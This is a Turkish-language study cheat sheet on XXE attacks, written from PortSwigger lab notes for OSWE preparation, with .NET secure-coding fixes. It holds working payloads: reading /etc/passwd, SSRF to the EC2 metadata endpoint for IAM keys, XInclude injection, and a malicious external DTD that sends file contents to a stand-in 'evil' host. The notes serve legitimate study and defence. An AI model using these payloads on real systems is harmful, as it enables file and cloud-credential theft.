# XXE (XML External Entity) Cheat Sheet (OSWE odaklı + .NET secure code review)

> **Kural:** XML parser external entity'yi çözüyorsa → dosya oku, SSRF, OOB exfil. Mekanizma: entity = substitution; `SYSTEM "file://..."` parser'ın resolver'ına dosyayı okutup içeriği yerine basar. Fix: `DtdProcessing.Prohibit` + `XmlResolver = null`.

---

## 0. Tanım + XXE vs XML injection
- **XML injection** (geniş): XML içeriğini/yapısını manipüle etmek (tag enjekte, XPath injection, logic bypass).
- **XXE** (dar, daha yıkıcı): parser'ın **external entity** özelliğini sömürmek → dosya okuma / SSRF / RCE.

**Entity nedir:** XML'in substitution özelliği (makro). Built-in: `&amp;`→`&`. Custom: sen tanımlarsın. Parser `&xxe;` görünce tanımına bakıp **genişletir** (expand). External ise resolver dış kaynağı getirir.

---

## 1. Entity türleri
```xml
<!ENTITY name "value">                          <!-- internal (düz string) -->
<!ENTITY xxe SYSTEM "file:///etc/passwd">        <!-- external general (&xxe;) -->
<!ENTITY % pe SYSTEM "http://evil/evil.dtd">     <!-- parameter entity (%pe;) -->
```
- **General entity** `&name;` → doküman gövdesinde
- **Parameter entity** `%name;` → sadece DTD içinde; blind/kısıtlı durumda kullanılır

---

## 2. Dosya okuma (retrieve files)
```xml
<?xml version="1.0"?>
<!DOCTYPE foo [ <!ENTITY xxe SYSTEM "file:///etc/passwd"> ]>
<stockCheck><productId>&xxe;</productId><storeId>1</storeId></stockCheck>
```
- Değerin **cevaba yansıdığı** alana `&xxe;` koy (productId "Invalid product ID: ..." ile yansır)
- `&xxe;` → parser `/etc/passwd`'i okur, içeriği yerine basar

> **Lab çözüldü:** productId=`&xxe;` → /etc/passwd cevapta.

---

## 3. SSRF (file:// yerine http://)
```xml
<!DOCTYPE foo [ <!ENTITY xxe SYSTEM "http://169.254.169.254/latest/meta-data/iam/security-credentials/admin"> ]>
```
- Aynı resolver, farklı şema → parser URL'ye **istek atar** = XXE üzerinden SSRF
- EC2 metadata'yı iteratif gez → IAM `SecretAccessKey` (Capital One ihlali)

> **Lab çözüldü:** `&xxe;` = `http://169.254.169.254/...` → metadata API → IAM key.

---

## 4. Blind XXE (cevap dönmüyor)

### 4a. OOB interaction (⚠️ Burp Collaborator/Pro gerekir — lab firewall sadece Collaborator'a izin verir)
```xml
<!DOCTYPE foo [ <!ENTITY xxe SYSTEM "http://COLLABORATOR-DOMAIN"> ]>
```
Parser URL'yi getirir → DNS+HTTP sinyali → blind XXE kanıtı. (Gerçek dünyada interactsh/webhook.site; PortSwigger lab'ında firewall yüzünden sadece Collaborator.)

### 4b. Error messages (Collaborator GEREKMEZ ✅ — veri cevapta)
Kötü niyetli external DTD + parameter entity ile dosya içeriğini bir **parse hatasına** gömdürürsün → hata mesajında görünür.

### 4c. Malicious external DTD (exfiltration, ⚠️ Collaborator gerekir)
Kendi sunucunda DTD barındır, parameter entity ile dosya içeriğini OOB sızdır:
```xml
<!-- evil.dtd -->
<!ENTITY % file SYSTEM "file:///etc/passwd">
<!ENTITY % eval "<!ENTITY &#x25; exfil SYSTEM 'http://evil/?x=%file;'>">
%eval; %exfil;
```

---

## 5. Gizli saldırı yüzeyi (DOCTYPE kontrol edemediğinde)

### 5a. XInclude (input sunucu XML'ine gömülüyor)
Request XML değil (form-urlencoded), sunucu değerini kendi XML'ine koyup parse ediyor → DOCTYPE koyamazsın → XInclude enjekte et:
```xml
<foo xmlns:xi="http://www.w3.org/2001/XInclude"><xi:include parse="text" href="file:///etc/passwd"/></foo>
```
- `parse="text"` → dosya geçerli XML değilse düz metin dahil et (hint)
- Bunu `productId` değerine koy, Ctrl+U ile URL-encode

> **Lab çözüldü:** productId = XInclude direktifi → /etc/passwd.

### 5b. File upload (SVG/DOCX/XLSX XML içerir)
Resim/ofis dosyaları XML tabanlı → içine XXE göm (SVG'de `<!DOCTYPE>` + `&xxe;`), yükle → işlenirken dosya okunur.

---

## 6. .NET / secure code review (mülakat ⭐)

Tehlikeli — DTD/entity açık parser:
```csharp
// TEHLİKELİ (eski/yanlış config)
var doc = new XmlDocument();   // .NET <4.5.2'de XmlResolver default DOLU
doc.LoadXml(userXml);
var reader = XmlReader.Create(stream, new XmlReaderSettings { DtdProcessing = DtdProcessing.Parse });
```

**Fix:**
```csharp
var settings = new XmlReaderSettings {
    DtdProcessing = DtdProcessing.Prohibit,   // DTD'yi engelle → entity tanımlanamaz
    XmlResolver = null                         // dış kaynak çözme kapalı → SYSTEM getiremez
};
// XmlDocument: doc.XmlResolver = null;
```
- Modern `XmlReader` (.NET 4.0+) default `DtdProcessing.Prohibit` — ama `XmlDocument`, `XmlTextReader`, eski SOAP kodu açık olabilir
- SOAP/legacy servisler klasik XXE kaynağı

**Mülakat cümlesi:** *"XXE parser external entity'yi çözünce olur — &xxe; ile file:// dosya okur, http:// ile SSRF yapar. Fix: DtdProcessing.Prohibit + XmlResolver=null; external entity çözülmezse saldırı yok. .NET'te XmlDocument ve eski SOAP kodu riskli, modern XmlReader default güvenli."*

---

## 7. Tespit metodolojisi
1. XML/yapısal veri alan endpoint bul (Content-Type `application/xml`, SOAP, veya form-data ama XML'e dönüşen)
2. **Form-data ise:** değere `<`, `&test;` enjekte et → **XML parse hatası** dönerse → backend XML (→ XInclude)
3. XML ise: DOCTYPE + `<!ENTITY xxe SYSTEM "file:///etc/passwd">` + `&xxe;` yansıyan alana
4. Cevap dönmüyorsa (blind): `http://` ile OOB (Collaborator) veya error-message tekniği
5. DOCTYPE yasaksa: XInclude; dosya upload varsa: SVG XXE

---

## Çözülen lab'lar
- Exploiting XXE using external entities to retrieve files (`&xxe;` = file:///etc/passwd)
- Exploiting XXE to perform SSRF attacks (http://169.254.169.254 → IAM key)
- Exploiting XInclude to retrieve files (form-data → `<xi:include parse="text">`)

## Sıradaki (Collaborator gerektirmeyenler — Community'de çalışır)
- [ ] Blind XXE to retrieve data via error messages (parameter entity + external DTD, veri hatada)
- [ ] XXE via image file upload (SVG)

## Pro gerekli (OSWE için Burp Pro alınca)
- [ ] Blind XXE with OOB interaction (Collaborator)
- [ ] Blind XXE via XML parameter entities (Collaborator)
- [ ] Exfiltrate data using malicious external DTD (Collaborator)
- [ ] Repurposing a local DTD (Expert)